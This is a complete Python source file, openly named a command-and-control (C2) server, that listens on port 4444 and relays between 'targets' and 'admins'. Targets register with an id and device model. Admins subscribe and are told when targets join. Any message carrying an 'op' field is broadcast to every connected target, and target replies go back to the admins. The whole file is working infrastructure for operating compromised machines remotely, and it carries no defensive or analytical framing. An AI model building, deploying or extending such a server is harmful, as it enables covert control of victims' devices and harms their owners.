# c2_server.py — relay target <-> admin (versi GitHub-ready)
import socket, threading, json

HOST = "0.0.0.0"
PORT = 4444
targets = {}
admins  = set()

def send_to_admins(msg):
    data = (msg + "\n").encode()
    for a in list(admins):
        try: a.sendall(data)
        except: admins.discard(a)

def handle(conn, addr):
    print(f"[+] {addr}")
    buf = b""
    try:
        while True:
            ch = conn.recv(65536)
            if not ch: break
            buf += ch
            while b"\n" in buf:
                line, buf = buf.split(b"\n", 1)
                try: msg = json.loads(line.decode())
                except: continue

                if msg.get("role") == "admin" and msg.get("op") == "subscribe":
                    admins.add(conn)
                    conn.sendall((json.dumps({"type":"admin_ok","targets":list(targets.keys())}) + "\n").encode())
                    continue

                if msg.get("type") == "hello":
                    targets[msg.get("id","unknown")] = conn
                    send_to_admins(json.dumps({"type":"target_join","id":msg.get("id"),"model":msg.get("model")}))
                    continue

                if "op" in msg:
                    for tid, ts in targets.items():
                        try: ts.sendall((json.dumps(msg) + "\n").encode())
                        except: pass
                else:
                    send_to_admins(json.dumps(msg))
    except Exception as e:
        print(f"[!] {addr}: {e}")
    finally:
        for tid, ts in list(targets.items()):
            if ts == conn: del targets[tid]
        admins.discard(conn)
        conn.close()

s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((HOST, PORT))
s.listen(50)
print(f"[*] C2 listening {HOST}:{PORT}")
while True:
    c, a = s.accept()
    threading.Thread(target=handle, args=(c,a), daemon=True).start()
